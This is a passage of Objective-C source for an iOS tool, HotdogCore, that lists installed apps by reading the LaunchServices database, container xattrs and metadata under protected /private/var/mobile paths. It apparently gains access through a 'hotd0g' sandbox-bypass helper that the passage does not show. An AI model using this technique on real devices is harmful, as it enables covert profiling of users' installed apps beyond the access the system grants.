    NSString *cached = [NSUserDefaults.standardUserDefaults stringForKey:@"AILLSStorePath"];
    if (cached.length) {
        int64_t handle = ail_hotdog_token(cached.stringByDeletingLastPathComponent);
        if (handle >= 0) {
            NSData *data = [NSData dataWithContentsOfFile:cached];
            ail_hd_release(handle);
            if (data.length > 4096 && memcmp(data.bytes, "bdsl", 4) == 0) {
                ail_log(@"lsstore: using remembered %@", cached.lastPathComponent);
                return data;
            }
        }
    }
    NSString *root = @"/private/var/mobile/Containers/Data/InternalDaemon";
    NSArray<NSString *> *daemons = ail_hotdog_list_dir(root);
    if (!daemons) {
        ail_log(@"lsstore: cannot list InternalDaemon containers");
        return nil;
    }
    NSString *bestPath = nil;
    NSDate *bestDate = nil;
    NSFileManager *fm = [NSFileManager defaultManager];
    for (NSString *daemon in daemons) {
        NSString *caches = [daemon stringByAppendingPathComponent:@"Library/Caches"];
        NSArray<NSString *> *files = ail_hotdog_list_dir(caches);
        for (NSString *file in files) {
            NSString *name = file.lastPathComponent;
            if (![name hasPrefix:@"com.apple.LaunchServices-"] || ![name hasSuffix:@".csstore"]) continue;
            NSDictionary *attrs = [fm attributesOfItemAtPath:file error:nil];
            unsigned long long size = [attrs[NSFileSize] unsignedLongLongValue];
            if (size < 4096 || size > 64 * 1024 * 1024) continue;
            NSDate *modified = attrs[NSFileModificationDate];
            if (!bestPath || [modified compare:bestDate] == NSOrderedDescending) {
                bestPath = file;
                bestDate = modified;
            }
        }
    }
    if (!bestPath) {
        ail_log(@"lsstore: no csstore found under InternalDaemon (%lu containers)", (unsigned long)daemons.count);
        return nil;
    }
    ail_log(@"lsstore: using %@", bestPath.lastPathComponent);
    [NSUserDefaults.standardUserDefaults setObject:bestPath forKey:@"AILLSStorePath"];
    // Stable read: stat before and after must agree.
    for (int attempt = 0; attempt < 3; attempt++) {
        NSDictionary *before = [fm attributesOfItemAtPath:bestPath error:nil];
        NSData *data = [NSData dataWithContentsOfFile:bestPath];
        NSDictionary *after = [fm attributesOfItemAtPath:bestPath error:nil];
        if (data && [before[NSFileSize] isEqual:after[NSFileSize]] &&
            [before[NSFileModificationDate] isEqual:after[NSFileModificationDate]]) {
            return data;
        }
    }
    ail_log(@"lsstore: store kept changing while reading");
    return nil;
}

/// Bundle ID from container xattrs (identifier, or identity on iOS 27.2+).
static NSString *ail_bundle_id_from_xattr(NSString *containerPath)
{
    const char *path = containerPath.fileSystemRepresentation;
    char buffer[1024];
    ssize_t len = getxattr(path, "com.apple.containermanager.identifier", buffer, sizeof(buffer) - 1, 0, 0);
    if (len > 0) {
        buffer[len] = 0;
        NSString *value = [NSString stringWithUTF8String:buffer];
        if (ail_looks_like_bundle_id(value)) return value;
    }
    len = getxattr(path, "com.apple.containermanager.identity", buffer, sizeof(buffer) - 1, 0, 0);
    if (len > 0) {
        buffer[len] = 0;
        NSString *text = [NSString stringWithUTF8String:buffer];
        for (NSString *line in [text componentsSeparatedByCharactersInSet:NSCharacterSet.newlineCharacterSet]) {
            NSString *trimmed = [line stringByTrimmingCharactersInSet:NSCharacterSet.whitespaceCharacterSet];
            if ([trimmed hasPrefix:@"identifier:"]) {
                NSString *value = [[trimmed substringFromIndex:@"identifier:".length]
                    stringByTrimmingCharactersInSet:NSCharacterSet.whitespaceCharacterSet];
                if (ail_looks_like_bundle_id(value)) return value;
            }
        }
    }
    return nil;
}

#pragma mark - App enumeration (metadata only)

@implementation HotdogCore

+ (NSArray<NSDictionary<NSString *, NSString *> *> *)enumerateInstalledAppsWithLog:(NSMutableArray<NSString *> *)log
                                                              carrierFolderPath:(NSString *)carrierFolderPath {
    NSMutableArray<NSDictionary<NSString *, NSString *> *> *results = [NSMutableArray array];
    @synchronized ([HotdogCore class]) { gAILLog = log; }

#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR
    NSString *appsRoot = @"/private/var/mobile/Containers/Data/Application";
    [log addObject:[NSString stringWithFormat:@"hotd0g 状态: %@", ail_hotdog_status()]];
    ail_hd_clear_failures();
    int64_t handle = ail_hotdog_token(appsRoot);
    if (handle < 0) {
        [log addObject:[NSString stringWithFormat:@"无法取得应用容器目录授权 (code %lld): %@", handle, ail_hotdog_status()]];
        NSString *identity = ail_hotdog_identity_problem();
        if (identity.length) [log addObject:identity];
        if (ail_hotdog_service_refused()) {
            [log addObject:@"系统 Shortcuts 服务无响应，重启手机后再试"];
        }
        @synchronized ([HotdogCore class]) { gAILLog = nil; }
        return results;
    }
    NSArray<NSString *> *children = ail_hotdog_list_dir(appsRoot);
    if (!children) {
        [log addObject:@"应用容器目录列举失败"];
        ail_hd_release(handle);
        @synchronized ([HotdogCore class]) { gAILLog = nil; }
        return results;
    }
    [log addObject:[NSString stringWithFormat:@"应用数据容器共 %lu 个，正在读取标识（只读元数据，不读应用数据）",
                    (unsigned long)children.count]];

    // LaunchServices database: container -> bundle ID and bundle ID -> name.
    // Intersected with containers that actually exist on disk below, so
    // records of uninstalled apps are dropped.
    NSDictionary *lsContainers = nil, *lsNames = nil;
    NSData *storeData = ail_read_ls_store();
    if (storeData) {
        ail_parse_ls_store(storeData, &lsContainers, &lsNames);
    }
    [log addObject:[NSString stringWithFormat:@"LaunchServices 数据库映射 %lu 个容器、%lu 个名称",
                    (unsigned long)lsContainers.count, (unsigned long)lsNames.count]];

    NSUInteger noMetadata = 0, fromStore = 0, fromXattr = 0, fromPlist = 0, fromStoreNames = 0;
    NSMutableSet<NSString *> *seen = [NSMutableSet set];
    for (NSString *child in children) {
        @autoreleasepool {
            // Only identifiers are read; app data contents are not touched.
            NSString *bundleID = lsContainers[child];
            if (bundleID) fromStore++;
            if (!bundleID) {
                bundleID = ail_bundle_id_from_xattr(child);
                if (bundleID) fromXattr++;
            }
            if (!bundleID) {
                NSString *metaPath = [child stringByAppendingPathComponent:@".com.apple.mobile_container_manager.metadata.plist"];
                NSDictionary *meta = [NSDictionary dictionaryWithContentsOfFile:metaPath];
                bundleID = meta[@"MCMMetadataIdentifier"];
                if (![bundleID isKindOfClass:NSString.class] || !bundleID.length) {
                    int64_t childHandle = ail_hotdog_token(child);
                    if (childHandle >= 0) {
                        bundleID = ail_bundle_id_from_xattr(child);
                        if (!bundleID) {
                            meta = [NSDictionary dictionaryWithContentsOfFile:metaPath];
                            bundleID = meta[@"MCMMetadataIdentifier"];
                        }
                        ail_hd_release(childHandle);
                    }
                }
                if ([bundleID isKindOfClass:NSString.class] && bundleID.length) fromPlist++;
            }
            if (![bundleID isKindOfClass:NSString.class] || !bundleID.length) {
                noMetadata++;
                continue;
            }
            if ([seen containsObject:bundleID]) continue;
            [seen addObject:bundleID];
            NSMutableDictionary *entry = [NSMutableDictionary dictionary];
            entry[@"bundleID"] = bundleID;
            entry[@"name"] = lsNames[bundleID] ?: bundleID;
            if (lsNames[bundleID]) fromStoreNames++;
            entry[@"category"] = [bundleID hasPrefix:@"com.apple."] ? @"system" : @"user";
            [results addObject:entry];
        }
    }
    ail_hd_release(handle);
    [log addObject:[NSString stringWithFormat:@"识别 %lu 个应用（数据库 %lu、xattr %lu、元数据 %lu），%lu 个容器无标识，数据库给出名称 %lu 个",
                    (unsigned long)results.count, (unsigned long)fromStore,
                    (unsigned long)fromXattr, (unsigned long)fromPlist,
                    (unsigned long)noMetadata, (unsigned long)fromStoreNames]];
#else
    [log addObject:@"模拟器不支持 hotd0g 枚举"];
#endif
    @synchronized ([HotdogCore class]) { gAILLog = nil; }
    return results;
}

@end
